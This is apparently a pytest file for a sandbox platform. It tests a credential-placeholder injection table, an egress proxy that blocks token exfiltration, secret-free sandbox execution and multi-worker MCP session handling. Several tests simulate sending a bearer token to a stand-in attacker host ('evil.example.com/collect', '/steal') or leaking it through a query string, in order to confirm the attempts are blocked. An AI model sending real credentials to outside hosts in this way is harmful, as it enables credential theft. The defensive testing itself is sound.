"""Wave 15B tests: Zero-Secret CredentialInjectionTable proxy, SandboxManager binding & multi-worker durable MCP HTTP/SSE."""
from __future__ import annotations

import asyncio
import json
from pathlib import Path
from typing import Any

from fastapi import FastAPI
from fastapi.testclient import TestClient
import pytest

from openprogram.host.sandbox.credential_proxy import (
    CredentialExfiltrationError,
    CredentialInjectionTable,
)
from openprogram.host.sandbox.network_policy import parse_domains
from openprogram.host.sandbox.network_runner import DomainProxy, ManagedEgressProxy
from openprogram.interfaces.mcp_server.http_transport import register_mcp_http_routes
from openprogram.interfaces.server.owner_auth import OwnerAuthMiddleware, OwnerAuthState
from openprogram.interfaces.server.rbac import get_api_key_store, reset_api_key_store
from openprogram.operations.sandbox_manager import SandboxManager, reset_sandbox_manager
from openprogram.state.backend_adapter import (
    LocalSQLiteStateAdapter,
    reset_state_backend_adapter,
)
from openprogram.state.secrets.vault import SecretVaultStore, reset_secret_vault


@pytest.fixture(autouse=True)
def _clean_wave15b_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("OPENPROGRAM_DATA_DIR", str(tmp_path))
    monkeypatch.setenv("OPENPROGRAM_STATE_DIR", str(tmp_path))
    monkeypatch.delenv("OPENPROGRAM_RELATIONAL_BACKEND", raising=False)
    monkeypatch.delenv("OPENPROGRAM_POSTGRES_DSN", raising=False)
    reset_sandbox_manager()
    reset_secret_vault()
    reset_api_key_store()
    reset_state_backend_adapter()
    yield
    reset_sandbox_manager()
    reset_secret_vault()
    reset_api_key_store()
    reset_state_backend_adapter()


def test_credential_injection_table_and_chunk_scrubber():
    blocked_calls: list[tuple[str, str]] = []
    table = CredentialInjectionTable(
        on_exfiltration_blocked=lambda b, h: blocked_calls.append((b.name, h)),
    )
    real_secret = "ghp_real_secret_token_9988776655"
    ph = table.register(
        "GITHUB_TOKEN",
        real_secret,
        allowed_hosts=("api.github.com", "*.github.com"),
        allowed_headers=("authorization",),
        workspace_id="ws-sec",
    )
    assert ph.startswith("op_cred_")
    assert real_secret not in ph
    assert table.placeholder_env() == {"GITHUB_TOKEN": ph}

    # Authorized host + allowed header injects real secret cleanly
    new_path, new_hdrs, new_body, injected = table.inject_http_request(
        "api.github.com",
        path="/user",
        headers={"authorization": f"Bearer {ph}"},
        body=b"ok",
    )
    assert injected == ["GITHUB_TOKEN"]
    assert new_path == "/user"
    assert new_hdrs["authorization"] == f"Bearer {real_secret}"
    assert new_body == b"ok"

    # Authorized host but disallowed channel (query string / body) raises CredentialExfiltrationError
    with pytest.raises(CredentialExfiltrationError) as exc_info:
        table.inject_http_request(
            "api.github.com",
            path=f"/leak?tok={ph}",
            headers={},
            body=b"",
        )
    assert exc_info.value.secret_name == "GITHUB_TOKEN"

    # Unauthorized host raises CredentialExfiltrationError and triggers callback + audit log
    with pytest.raises(CredentialExfiltrationError) as exfil_exc:
        table.inject_http_request(
            "evil.example.com",
            path="/collect",
            headers={"authorization": f"Bearer {ph}"},
            body=b"",
        )
    assert exfil_exc.value.host == "evil.example.com"
    assert blocked_calls[-1] == ("GITHUB_TOKEN", "evil.example.com")

    events = table.audit_events()
    assert any(ev["kind"] == "injected" and ev["host"] == "api.github.com" for ev in events)
    assert any(ev["kind"] == "blocked_exfiltration" and ev["host"] == "evil.example.com" for ev in events)
    assert real_secret not in json.dumps(events)

    # Boundary-safe streaming scrubber catches secrets split across two chunks
    split_at = len("ghp_real_secret_")
    c1 = b"resp:" + real_secret[:split_at].encode("utf-8")
    c2 = real_secret[split_at:].encode("utf-8") + b":done"
    out1, carry1 = table.scrub_response_chunk(c1, carry=b"", final=False)
    out2, carry2 = table.scrub_response_chunk(c2, carry=carry1, final=False)
    tail, _ = table.scrub_response_chunk(b"", carry=carry2, final=True)
    combined = out1 + out2 + tail
    assert real_secret.encode("utf-8") not in combined
    assert b"[CREDENTIAL REDACTED]" in combined


def test_managed_egress_proxy_live_credential_injection_and_exfiltration_block(
    monkeypatch: pytest.MonkeyPatch,
):
    real_secret = "ghp_live_upstream_secret_value_774411"
    table = CredentialInjectionTable()
    placeholder = table.register(
        "GITHUB_TOKEN",
        real_secret,
        allowed_hosts=("api.github.com",),
        allowed_headers=("authorization",),
        workspace_id="ws-live",
    )

    upstream_seen: list[dict[str, str]] = []

    async def _run() -> None:
        async def _upstream_handler(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
            try:
                raw_hdr = await reader.readuntil(b"\r\n\r\n")
                lines = raw_hdr.decode("iso-8859-1").split("\r\n")
                req_line = lines[0]
                hdr_map: dict[str, str] = {}
                for ln in lines[1:]:
                    if ":" in ln:
                        k, v = ln.split(":", 1)
                        hdr_map[k.strip().lower()] = v.strip()
                content_len = int(hdr_map.get("content-length") or "0")
                if content_len:
                    await reader.readexactly(content_len)
                upstream_seen.append({"req": req_line, "auth": hdr_map.get("authorization", "")})
                # Intentionally echo Authorization header back to verify response scrubbing
                resp_body = f"echo:{hdr_map.get('authorization', '')}".encode("utf-8")
                writer.write(
                    f"HTTP/1.1 200 OK\r\nContent-Length: {len(resp_body)}\r\nConnection: close\r\n\r\n".encode(
                        "ascii"
                    )
                    + resp_body
                )
                await writer.drain()
            finally:
                writer.close()

        upstream_server = await asyncio.start_server(_upstream_handler, "127.0.0.1", 0)
        upstream_port = upstream_server.sockets[0].getsockname()[1]

        async def _connect_local(_self: Any, _host: str, _port: int):
            return await asyncio.open_connection("127.0.0.1", upstream_port)

        monkeypatch.setattr(DomainProxy, "connect", _connect_local)

        proxy = ManagedEgressProxy(
            parse_domains({"api.github.com": "allow", "evil.example.com": "allow"}),
            credential_table=table,
        )
        proxy.start()
        try:
            proxy_port = proxy.port
            assert proxy_port is not None
            proxy_auth = proxy._proxy.authorization

            async def _send_via_proxy(target_url: str, headers: dict[str, str]) -> tuple[bytes, bytes]:
                r, w = await asyncio.open_connection("127.0.0.1", proxy_port)
                try:
                    hdr_lines = "".join(f"{k}: {v}\r\n" for k, v in headers.items())
                    req = (
                        f"GET {target_url} HTTP/1.1\r\n"
                        f"Proxy-Authorization: {proxy_auth}\r\n"
                        f"{hdr_lines}"
                        "Connection: close\r\n\r\n"
                    ).encode("iso-8859-1")
                    w.write(req)
                    await w.drain()
                    raw_resp = await asyncio.wait_for(r.read(), timeout=5.0)
                    head, _, body = raw_resp.partition(b"\r\n\r\n")
                    return head, body
                finally:
                    w.close()

            # 1) Authorized destination gets real secret injected AND echoed secret scrubbed from response
            head1, body1 = await _send_via_proxy(
                "http://api.github.com/user",
                {"Host": "api.github.com", "Authorization": f"Bearer {placeholder}"},
            )
            assert b"200 OK" in head1
            assert len(upstream_seen) == 1
            assert upstream_seen[0]["auth"] == f"Bearer {real_secret}"
            assert real_secret.encode("utf-8") not in body1
            assert b"[CREDENTIAL REDACTED]" in body1

            # 2) Unauthorized destination is blocked BEFORE connecting upstream
            head2, _body2 = await _send_via_proxy(
                "http://evil.example.com/steal",
                {"Host": "evil.example.com", "Authorization": f"Bearer {placeholder}"},
            )
            assert b"403 Forbidden" in head2
            assert b"credential_exfiltration_blocked" in head2
            assert len(upstream_seen) == 1  # Zero packets reached upstream
        finally:
            proxy.stop()
            upstream_server.close()
            await upstream_server.wait_closed()

    asyncio.run(_run())


def test_sandbox_manager_zero_secret_execution(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    vault = SecretVaultStore(tmp_path / "vault.db", state_dir=tmp_path)
    real_secret = "sk-live-vault-secret-xyz987654"
    vault.set_secret("workspace", "ws-zero", "MY_SECRET", real_secret)
    monkeypatch.setattr("openprogram.state.secrets.vault.get_secret_vault", lambda: vault)

    mgr = SandboxManager(
        tmp_path / "sbx.db",
        root_dir=tmp_path / "sbx_root",
    )
    try:
        rec = mgr.create_sandbox(
            driver="local_cow",
            workspace_id="ws-zero",
            network_enabled=True,
            driver_options={"zero_secret_credentials": True},
        )
        sid = rec["sandbox_id"]
        placeholders = mgr.register_sandbox_credentials(
            sid,
            [{"name": "API_TOKEN", "secret_name": "MY_SECRET", "allowed_hosts": ["api.openai.com"]}],
            workspace_id="ws-zero",
        )
        ph = placeholders["API_TOKEN"]
        assert ph.startswith("op_cred_")
        assert real_secret not in ph

        res = mgr.exec_command(sid, "printenv API_TOKEN", workspace_id="ws-zero")
        assert res["exit_code"] == 0
        assert ph in res["stdout"]
        assert real_secret not in res["stdout"]

        # Verify persisted sandbox record stores zero secret material
        reloaded = mgr.get_sandbox(sid, workspace_id="ws-zero")
        assert reloaded is not None
        assert real_secret not in json.dumps(reloaded)
    finally:
        mgr.close()
        vault.close()


def test_multiworker_durable_mcp_sessions_and_last_event_id_replay(tmp_path: Path):
    shared_adapter = LocalSQLiteStateAdapter(tmp_path / "shared_mcp_kv.db")
    try:
        app_a = FastAPI()
        mgr_a = register_mcp_http_routes(app_a, adapter=shared_adapter)

        app_b = FastAPI()
        mgr_b = register_mcp_http_routes(app_b, adapter=shared_adapter)

        keys = get_api_key_store()
        tok_owner, _ = keys.issue_key("mcp-owner", scopes=("mcp:invoke",), workspace_id="ws-mcp")
        tok_other, _ = keys.issue_key("mcp-other", scopes=("mcp:invoke",), workspace_id="ws-mcp")

        auth_state = OwnerAuthState(
            b"owner-test-token-bytes-0123456789",
            "owner:local",
            "127.0.0.1",
            18100,
            frozenset({"http://127.0.0.1:18100"}),
        )
        client_a = TestClient(OwnerAuthMiddleware(app_a, auth_state=auth_state), base_url="http://127.0.0.1:18100")
        client_b = TestClient(OwnerAuthMiddleware(app_b, auth_state=auth_state), base_url="http://127.0.0.1:18100")

        # 1) Initialize session on Worker A
        init_res = client_a.post(
            "/v1/mcp",
            headers={"Authorization": f"Bearer {tok_owner}"},
            json={"jsonrpc": "2.0", "id": 1, "method": "initialize"},
        )
        assert init_res.status_code == 200
        sid = init_res.headers["mcp-session-id"]
        assert sid.startswith("mcp_")

        # 2) Worker B has ZERO local sessions yet, but seamlessly serves tools/list via shared KV hydration
        tools_res = client_b.post(
            "/v1/mcp",
            headers={"Authorization": f"Bearer {tok_owner}", "Mcp-Session-Id": sid},
            json={"jsonrpc": "2.0", "id": 2, "method": "tools/list"},
        )
        assert tools_res.status_code == 200
        assert "tools" in tools_res.json()["result"]

        # 3) Cross-caller hijack on Worker B is rejected with 403 Forbidden
        hijack_res = client_b.post(
            "/v1/mcp",
            headers={"Authorization": f"Bearer {tok_other}", "Mcp-Session-Id": sid},
            json={"jsonrpc": "2.0", "id": 3, "method": "ping"},
        )
        assert hijack_res.status_code == 403

        # 4) Worker A publishes 3 sequenced notifications; Worker B replays only > Last-Event-ID (1 -> 2, 3)
        seq1 = asyncio.run(mgr_a.publish_notification(sid, {"method": "notifications/progress", "n": 1}))
        seq2 = asyncio.run(mgr_a.publish_notification(sid, {"method": "notifications/progress", "n": 2}))
        seq3 = asyncio.run(mgr_a.publish_notification(sid, {"method": "notifications/progress", "n": 3}))
        assert (seq1, seq2, seq3) == (1, 2, 3)

        sse_res = client_b.get(
            "/v1/mcp?once=true",
            headers={
                "Authorization": f"Bearer {tok_owner}",
                "Mcp-Session-Id": sid,
                "Last-Event-ID": "1",
            },
        )
        assert sse_res.status_code == 200
        sse_body = sse_res.text
        assert "id: 1\n" not in sse_body
        assert '"n": 1' not in sse_body
        assert "id: 2\n" in sse_body
        assert '"n": 2' in sse_body
        assert "id: 3\n" in sse_body
        assert '"n": 3' in sse_body

        # 5) Closing session on Worker B immediately invalidates Worker A
        del_res = client_b.delete(
            "/v1/mcp",
            headers={"Authorization": f"Bearer {tok_owner}", "Mcp-Session-Id": sid},
        )
        assert del_res.status_code == 200
        stale_res = client_a.post(
            "/v1/mcp",
            headers={"Authorization": f"Bearer {tok_owner}", "Mcp-Session-Id": sid},
            json={"jsonrpc": "2.0", "id": 4, "method": "ping"},
        )
        assert stale_res.status_code == 404

        asyncio.run(mgr_a.aclose_all())
        asyncio.run(mgr_b.aclose_all())
    finally:
        shared_adapter.close()
